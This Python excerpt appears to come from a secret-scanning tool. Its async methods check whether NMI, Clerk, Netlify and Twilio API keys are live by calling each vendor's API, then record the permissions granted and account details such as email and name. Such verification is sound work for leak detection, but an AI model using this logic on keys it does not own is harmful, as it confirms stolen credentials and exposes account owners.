        # NMI uses the security key as a POST parameter
        data = {
            "security_key": result.key_full,
            "type": "sale",
            "amount": "0.00",
        }
        try:
            async with session.post(
                "https://secure.nmi.com/api/query.php",
                data={"security_key": result.key_full},
                timeout=aiohttp.ClientTimeout(total=self.timeout),
            ) as resp:
                text = await resp.text()
                if resp.status == 200:
                    if "Invalid Security Key" in text or "Authentication Failed" in text:
                        result.is_live = False
                        result.confidence = 1.0
                    else:
                        result.is_live = True
                        result.confidence = 0.9
                        result.account_info["gateway"] = "nmi"
                        result.permissions.append("query:read")
                elif resp.status == 401:
                    result.is_live = False
                    result.confidence = 1.0
                else:
                    result.error = f"HTTP {resp.status}"
        except Exception as e:
            result.error = str(e)[:200]

    async def _validate_clerk(self, result: KeyValidation, extra: Dict):
        """Validate Clerk secret key via /v1/users endpoint."""
        session = await self._get_session()
        headers = {"Authorization": f"Bearer {result.key_full}"}
        try:
            async with session.get(
                "https://api.clerk.com/v1/users?limit=1",
                headers=headers,
                timeout=aiohttp.ClientTimeout(total=self.timeout),
            ) as resp:
                if resp.status == 200:
                    data = await resp.json()
                    result.is_live = True
                    result.confidence = 1.0
                    result.account_info["service"] = "clerk"
                    if isinstance(data, list):
                        result.account_info["user_count"] = f"{len(data)}+"
                    result.permissions.append("users:read")
                elif resp.status in (401, 403):
                    result.is_live = False
                    result.confidence = 1.0
                else:
                    result.error = f"HTTP {resp.status}"
        except Exception as e:
            result.error = str(e)[:200]

    async def _validate_netlify(self, result: KeyValidation, extra: Dict):
        """Validate Netlify personal access token via /api/v1/user."""
        session = await self._get_session()
        headers = {"Authorization": f"Bearer {result.key_full}"}
        try:
            async with session.get(
                "https://api.netlify.com/api/v1/user",
                headers=headers,
                timeout=aiohttp.ClientTimeout(total=self.timeout),
            ) as resp:
                if resp.status == 200:
                    data = await resp.json()
                    result.is_live = True
                    result.confidence = 1.0
                    result.account_info["email"] = data.get("email", "")
                    result.account_info["full_name"] = data.get("full_name", "")
                    result.permissions.append("user:read")
                    # Check sites  
                    try:
                        async with session.get(
                            "https://api.netlify.com/api/v1/sites?per_page=1",
                            headers=headers,
                            timeout=aiohttp.ClientTimeout(total=self.timeout),
                        ) as sites_resp:
                            if sites_resp.status == 200:
                                result.permissions.append("sites:read")
                    except Exception as _exc:
                        logger.debug(f"Suppressed Exception: {_exc}")
                elif resp.status in (401, 403):
                    result.is_live = False
                    result.confidence = 1.0
                else:
                    result.error = f"HTTP {resp.status}"
        except Exception as e:
            result.error = str(e)[:200]

    async def _validate_twilio_api(self, result: KeyValidation, extra: Dict):
        """Validate Twilio API Key (SK prefix, not Account SID).

        Twilio API keys (SK...) are used with an account SID + API secret.
        Without a paired account SID, we probe the key format validity.
        """
        sid = extra.get("sid", extra.get("account_sid", ""))
        secret = extra.get("secret", extra.get("api_secret", ""))
        if not sid:
            result.error = "Need Account SID to validate Twilio API key"
            result.confidence = 0.3
            return

        session = await self._get_session()
        auth = aiohttp.BasicAuth(result.key_full, secret or "dummy")
        url = f"https://api.twilio.com/2010-04-01/Accounts/{sid}.json"
        try:
            async with session.get(
                url, auth=auth,
                timeout=aiohttp.ClientTimeout(total=self.timeout),
            ) as resp:
                if resp.status == 200:
                    data = await resp.json()
                    result.is_live = True
                    result.confidence = 1.0
                    result.account_info["friendly_name"] = data.get("friendly_name", "")
                    result.account_info["status"] = data.get("status", "")
                    result.permissions.append("account:read")
                elif resp.status == 401:
                    result.is_live = False
                    result.confidence = 1.0
                else:
                    result.error = f"HTTP {resp.status}"
        except Exception as e:
            result.error = str(e)[:200]
